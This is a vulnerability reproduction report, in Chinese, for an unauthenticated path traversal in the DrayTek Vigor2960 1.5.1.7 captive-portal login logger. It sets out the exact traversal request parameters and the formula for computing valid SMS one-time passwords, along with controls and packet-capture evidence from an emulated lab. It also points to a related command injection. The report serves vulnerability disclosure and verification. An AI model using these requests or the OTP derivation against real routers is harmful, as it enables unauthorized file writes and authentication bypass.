# VULN-portallog-username-pathtrav —— DrayTek Vigor2960 1.5.1.7 未认证 `action=authuser` 门户 SMS 分支 `portal_login_logger` 用户名路径穿越（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：DrayTek Vigor2960，固件 1.5.1.7（revision 8229）；本地仿真镜像 `draytek-vigor2960:1.5.1.7`，镜像 digest `sha256:51d67688c797f6f52c7ec9f2330d9426c5dc80d5236f91e5e725e1699b0925c9`
- 漏洞组件：`/www/cgi-bin/mainfunction.cgi` 的 `authuser` 处理器（vaddr 0x2ee30）。它对 base64 解码后的 `formusername` 用 0xac80 过滤（**保留 `/`、`.`、`#`、`&`、`<`、`(`、`)` 与空格**），`strdup` 后的副本不做 `.`→`^` 变换；在 SMS 分支（`PHONENUMBER` 命中 `/var/sms_phone_auth` 记录第一字段，且 `portal_opt_send.sh` 对提交的 `formpassword` 输出 `ACCEPT`）得到 r5=5 后，落到 0x2f568 的公共日志分发：
  `system("/usr/sbin/portal_login_logger add '<username>' '<REMOTE_ADDR>' SMS")`（模板 0x3af04，`system` 0x2f584）
  `/usr/sbin/portal_login_logger` 以 `local file="${logDir}/${1}"` 拼路径（`logDir=/tmp/portal_login_log`），不校验 `../`，于是用户名 `../../tmp/<name>` 会把一条日志行写到日志目录之外
- 触发：未认证 POST `/cgi-bin/mainfunction.cgi`，
  `action=authuser&formusername=base64("../../tmp/w3p6_RVdcc7d36ff3")&formpassword=base64(<有效 SMS OTP>)&URL=http://example.com/&HOST=example.com&PHONENUMBER=12345678&rtick=1`
- 可观察现象（对照 → 触发，均在容器内用 `docker exec` 检查）：
  - 对照（穿越用户名 + 错误口令）：HTTP 200 错误页；日志目录外的 `/tmp/w3p6c_<tag>` 未创建
  - OTP/良性对照（有效 OTP + 良民用户名 `w3p6pl_<tag>`）：在 `/tmp/portal_login_log/w3p6pl_<tag>` 内创建（文件名取自用户名，留在日志目录里）
  - 上下文（有效 OTP + 穿越用户名，但**不带** `PHONENUMBER`）：日志目录外文件未创建
  - 触发：有效 OTP + 穿越用户名 + `PHONENUMBER=12345678` → `/fw/tmp/w3p6_RVdcc7d36ff3` 被创建（内容 `../../tmp/w3p6_RVdcc7d36ff3|172.17.0.1|SMS Phone User|2026/12/22 04:20`）
- 证据（本目录）：
  - `evidence/VULN-portallog-username-pathtrav.pcap` —— 54 帧真实 dumpcap 抓包（sha256 `31cf8ec719cd03e30ba3e9de3b19e4fcb0fd4ef046d03e0d2c7e26c819ea4417`，见 `evidence/SHA256SUMS`）
  - `poc/vuln-portallog-username-pathtrav.py` —— 独立可跑 PoC，末行 `REPRO_VERDICT: PASS ...`
  - 本报告
  - `repro-verify.sh` 结论：`REPRO_VERIFY: PASS`

## 2. 前置条件与边界

- 前置条件 1：门户启用（`general_conf.base.status=enable`）
- 前置条件 2：门户登录日志启用（`general_conf.base.portal_log_status=enable`；`portal_login_logger` 在非 `enable` 时直接 `return`）
- 前置条件 3：`/var/sms_phone_auth` 中有请求的 `PHONENUMBER`（chroot 下 `/var` → `/tmp`，即 `/fw/tmp/sms_phone_auth` 首行 `12345678 aa:bb:cc:dd:ee:ff 1700000000`，PoC 幂等修复）
- 前置条件 4：提交的 `formpassword` 被 `/usr/sbin/portal_opt_send.sh` 判为 `ACCEPT`。该脚本对 `md5(str(floor(epoch/10)+i) + SECRET + "3900")[:6]`（i=-9..8）做匹配；`SECRET=draytek$mac`，仿真 chroot 无 `/sys/class/net/eth0/address` 时 mac 为空 → `draytek`。PoC 用宿主时间按此公式算候选 OTP 逐一尝试（本次首个即命中）
- 该 action 无需会话；唯一「额外」入口条件是 OTP（真机上需设备 MAC 才能算，或配合同分支的命令注入 `VULN-authuser-sms-password-cmdinj`）
- 写入内容受限：`portal_login_logger` 追加一行 `<username>|<ip>|SMS Phone User|<date>`，并对超过 10 行的文件做 `sed -i '1d'` 截顶
- 不在本报告范围：真机；截断已有系统文件（只删自建 lab 文件）；`uci` 拒绝带 `/` 的 section 名，故本地（appuser）分支无法用于穿越

## 3. 复现环境

- 固件：DrayTek Vigor2960 `1.5.1.7_Beta`（revision 8229）；镜像 `draytek-vigor2960:1.5.1.7`
- 架构：ARM 32-bit（qemu-user 仿真），vendor lighttpd（mod_cgi 调 `mainfunction.cgi`，chroot `/fw`）
- 启动：`docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 draytek-vigor2960:1.5.1.7`（本次实际用容器 `vigor2960-rv3`、宿主端口 18123，抓包 filter `tcp port 18123`）
- 容器内改动（PoC 幂等自备）：`uci set general_conf.base.status=enable`、`portal_log_status=enable`；`/fw/tmp/sms_phone_auth` 首行记录

## 4. 复现步骤（可重跑）

```bash
KIT=/home/kali/ai/vul/kit
PROJ=/home/kali/ai/draytek_vigor2960_1.5.1.7
IMG=$(docker images --format '{{.Repository}}:{{.Tag}}' | grep ':1.5.1.7$' | head -1)
docker rm -f vigor2960-1517 2>/dev/null
docker run -d --name vigor2960-1517 -p 127.0.0.1:18096:80 "$IMG"
until curl -s --noproxy '*' -o /dev/null -w '%{http_code}' \
      http://127.0.0.1:18096/mobile/index.html | grep -q 200; do sleep 1; done
VIGOR_CONTAINER=vigor2960-1517 bash "$KIT/scripts/repro-verify.sh" \
     "$PROJ/poc/vuln-portallog-username-pathtrav.py" \
     --target http://127.0.0.1:18096 --cve VULN-portallog-username-pathtrav \
     --project "$PROJ" --capture-port 18096 --update-manifest --timeout 180
docker rm -f vigor2960-1517
```

PoC 用法：`REPRO_NONCE=RV-xxx python3 poc/vuln-portallog-username-pathtrav.py --target http://127.0.0.1:18096`
（`REPRO_NONCE` 由 `repro-verify.sh` 注入；PoC 把它放进每个请求的 `X-Repro-Nonce` 头，并派生穿越 marker 文件名）。
本次实际运行：容器 `vigor2960-rv3`，`--target http://127.0.0.1:18123`，抓包 filter `tcp port 18123`。

## 5. 判定依据（证据）

### 5.1 PCAP

- 文件：`evidence/VULN-portallog-username-pathtrav.pcap`，54 帧，sha256 `31cf8ec719cd03e30ba3e9de3b19e4fcb0fd4ef046d03e0d2c7e26c819ea4417`
- 本次运行 nonce：`RV-dcc7d36ff35429b681432758`（见 `MANIFEST.json`；PCAP 里可检索到 4 处，即 4 个请求的 `X-Repro-Nonce` 头）；`verified_at`：`2026-12-22T04:21:16Z`（见 `MANIFEST.json`）
- 抓包溯源（`evidence/MAP.tsv` 行）：iface=`any`，filter=`tcp port 18123`，started_at=`2026-12-22T04:20:28Z`，stopped_at=`2026-12-22T04:20:39Z`，tag=`rv-VULN-portallog-username-pathtrav-1797913228-2560514`；MAP.tsv 该行 nonce 列已按 MANIFEST.json 对齐为本次运行 nonce `RV-dcc7d36ff35429b681432758`
- 复核：`capinfos evidence/VULN-portallog-username-pathtrav.pcap`；`grep -a 'RV-dcc7d36ff35429b681432758' evidence/VULN-portallog-username-pathtrav.pcap`
- 逐流摘要（`tshark -r evidence/VULN-portallog-username-pathtrav.pcap -Y 'http.request.method' -T fields -e frame.number -e http.request.method -e http.request.uri`）：

| 帧 | 请求 | 响应 |
|---|---|---|
| 6 | POST `/cgi-bin/mainfunction.cgi`（对照：穿越用户名 + 错误口令） | 10: 200 |
| 20 | POST（OTP/良性对照：有效 OTP + 良民用户名） | 24: 200 |
| 34 | POST（上下文：有效 OTP + 穿越用户名，无 `PHONENUMBER`） | 38: 200 |
| 48 | POST（触发：有效 OTP + 穿越用户名 + `PHONENUMBER=12345678`） | 50: 200，82 B `{"response": {"status": -2...}}` |

### 5.2 关键响应 / 容器观察

- 对照（错误口令）：HTTP 200 正文 `<SCRIPT LANGUAGE="JavaScript">alert("Wrong Username or Password!!")...`；`chroot /fw test -e /tmp/w3p6c_<tag>` → 否
- OTP/良性对照：`chroot /fw cat /tmp/portal_login_log/w3p6pl_<tag>` 返回 `w3p6pl_RVdcc7d36ff3|172.17.0.1|SMS Phone User|2026/12/22 04:20`（文件名来自用户名，留在日志目录内）
- 上下文（无 `PHONENUMBER`）：HTTP 200 错误页；日志目录外文件未创建
- 触发：HTTP 200 正文 `{"response": {"status": -2, ...}}`；`chroot /fw cat /tmp/w3p6_RVdcc7d36ff3` 返回 `../../tmp/w3p6_RVdcc7d36ff3|172.17.0.1|SMS Phone User|2026/12/22 04:20`，即日志目录 `/tmp/portal_login_log` 之外生成了文件，第一字段就是原始（未做 `.`→`^` 变换）的穿越用户名

## 6. 对照与判定标准

| 步骤 | 输入 | 预期 | 实测 |
|---|---|---|---|
| 前提 | `uci get general_conf.base.status/portal_log_status`；`head -1 /fw/tmp/sms_phone_auth` | `enable` / `enable` / 12345678 记录 | 符合（PoC 幂等设置） |
| 对照 | 穿越用户名 + 错误口令 | 日志目录外不写 | 200 错误页，文件不存在 |
| OTP/良性 | 有效 OTP + 良民用户名 | 日志目录内写入 | `/tmp/portal_login_log/w3p6pl_<tag>` 存在，内容 4 段 |
| 上下文 | 有效 OTP + 穿越用户名，无 `PHONENUMBER` | SMS 分支不进入，日志目录外不写 | 200 错误页，文件不存在 |
| 触发 | 有效 OTP + 穿越用户名 + `PHONENUMBER=12345678` | 日志目录外生成文件，内容首字段为用户名 | `/tmp/w3p6_RVdcc7d36ff3` 存在，内容 `../../tmp/w3p6_RVdcc7d36ff3|172.17.0.1|SMS Phone User|2026/12/22 04:20` |

## 7. 没测 / 未成功的部分（如实边界）

- 只在 Docker + qemu-user 固件仿真里验证，未上真机，未测其它固件版本
- OTP 在仿真中按 `SECRET=draytek` 计算（chroot 缺 `/sys/class/net/eth0/address`，MAC 为空）；真机上 `SECRET` 需要设备 MAC。PoC 通过逐一试 18 个候选 OTP 命中，只做了 1 次有效请求
- 只创建了自建 marker 文件；没有对真实系统文件做 `sed -i '1d'` 截断验证（hunt 记录：超过 10 行的文件会被截顶）
- 本地（appuser）分支未用于穿越（`uci` 不接受带 `/` 的 section 名）
- 没测与同分支命令注入 `VULN-authuser-sms-password-cmdinj` 的组合利用（寻找 OTP 也可通过该注入绕过）
- hunt 阶段的封存事件在 `../draytek_vigor2960_1.5.1.7_build/hunt/findings/VULN-portallog-username-pathtrav.md`，与本复现交付互相独立

## 8. 参考

- `mainfunction.cgi` handler `authuser` vaddr 0x2ee30；状态闸 0x2ef2c；base64 解码 0xb180；0xac80 过滤 0x2f014；`strdup` 0x2f060；`.`→`^` 变换 0x2f074..0x2f0dc；SMS 分支 0x2f2d8..0x2f398（`portal_opt_send.sh` 模板 0x3ab0c，run_command 0x16e64）；日志分发 0x2f39c / 0x2f574 / `system` 0x2f584；模板 0x3af04 与 `/usr/sbin/portal_login_logger` 的 `local file="${logDir}/${1}"`
- 相关缺陷：`VULN-authuser-sms-password-cmdinj`（同分支口令命令注入）、`VULN-authusersms-sms-phone-auth-write`（未认证写入 `/var/sms_phone_auth`）
